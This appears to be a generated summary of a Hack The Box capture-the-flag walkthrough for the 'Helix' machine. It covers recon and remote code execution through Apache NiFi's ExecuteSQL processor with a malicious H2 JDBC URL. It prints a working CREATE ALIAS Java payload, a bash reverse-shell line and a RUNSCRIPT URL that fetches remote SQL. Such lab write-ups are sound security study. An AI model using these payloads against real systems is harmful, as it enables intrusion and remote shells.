# Helix

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ECFD516911C3B7BB`
> Repository: momenbasel/htb-writeups
> Original path: machines/medium/Helix/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/medium/Helix/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Hack The Box
**Difficulty:** medium

## Description

Helix is built around an exposed Apache NiFi 1.21.0 instance (vhost flow.helix.htb:8080/nifi) modelling an industrial ICS/SCADA workflow. The attack abuses NiFi's ExecuteSQL processor by pointing it at a malicious H2 Database JDBC URL. H2's CREATE ALIAS feature allows registration of Java methods as SQL aliases - calling that alias executes arbitrary Java in the NiFi JVM, yielding shell as the NiFi service account. Root follows standard sudo / service misconfig review.

## Concept

Helix is built around an exposed Apache NiFi 1.21.0 instance (vhost flow.helix.htb:8080/nifi) modelling an industrial ICS/SCADA workflow. The attack abuses NiFi's ExecuteSQL processor by pointing it at a malicious H2 Database JDBC URL. H2's CREATE ALIAS feature allows registration of Java methods as SQL aliases - calling that alias executes arbitrary Java in the NiFi JVM, yielding shell as the NiFi service account. Root follows standard sudo / service misconfig review.

## Objective

Reproduce the documented solution for Helix and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Apache NiFi enumeration and processor abuse
- ExecuteSQL processor as an RCE primitive
- H2 Database CREATE ALIAS Java method execution
- Controller service / processor creation with malicious JDBC URL
- Vhost discovery via DNS / Host: header fuzzing

## Tools

nmap, ffuf, file

## Phases

### recon: 1. Recon

Add flow.helix.htb to /etc/hosts.

```bash
nmap -p- --min-rate=10000 -sV -sC helix.htb
# 22  ssh
# 80  nginx
# 8080  Apache NiFi (after vhost discovery)

# vhost discovery
ffuf -u http://helix.htb -H "Host: FUZZ.helix.htb" -w subdomains.txt -mc 200
# -> flow.helix.htb resolved to :8080
```

### exploitation: 3. ExecuteSQL + H2 Java Alias RCE

Create a DBCPConnectionPool controller service pointing at a malicious H2 in-memory DB: Drop an ExecuteSQL processor: Start the processor / flowfile. NiFi loads the H2 driver, CREATE ALIAS registers the Java method, the CALL triggers it - reverse shell as the nifi service user. Alternative payload (single-line): with init.sql:

Documented artifact:
Database Connection URL:  jdbc:h2:mem:pwn;INIT=CREATE ALIAS PWN AS $$void pwn(String c) throws Exception { Runtime.getRuntime().exec(new String[]{"bash","-c",c}); }$$
Database Driver Class:    org.h2.Driver

### exploitation: 3. ExecuteSQL + H2 Java Alias RCE (command 2)

Create a DBCPConnectionPool controller service pointing at a malicious H2 in-memory DB: Drop an ExecuteSQL processor: Start the processor / flowfile. NiFi loads the H2 driver, CREATE ALIAS registers the Java method, the CALL triggers it - reverse shell as the nifi service user. Alternative payload (single-line): with init.sql:

Documented artifact:
CALL PWN('bash -c "bash -i >& /dev/tcp/{target_ip}/4444 0>&1"')

### exploitation: 3. ExecuteSQL + H2 Java Alias RCE (command 3)

Create a DBCPConnectionPool controller service pointing at a malicious H2 in-memory DB: Drop an ExecuteSQL processor: Start the processor / flowfile. NiFi loads the H2 driver, CREATE ALIAS registers the Java method, the CALL triggers it - reverse shell as the nifi service user. Alternative payload (single-line): with init.sql:

Documented artifact:
jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://{target_ip}/init.sql'

## Lessons Learned

- Any processor that accepts a JDBC URL is potentially a Java-alias RCE primitive (NiFi, ETL tools, BI dashboards). Always check H2 driver presence.
- H2 INIT=, RUNSCRIPT FROM, and CREATE ALIAS form a famous attack triad - regularly weaponised against Spring Boot dev consoles and now NiFi processors.
- ICS-themed boxes still tend to expose enterprise dataflow tools (NiFi, StreamSets, Apache Camel) on default vhost names like flow., ingest., pipeline..
- Greybox: when reviewing a NiFi flow XML, every DBCPConnectionPool with a non-static JDBC URL is suspicious.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/medium/Helix/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/medium/Helix/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
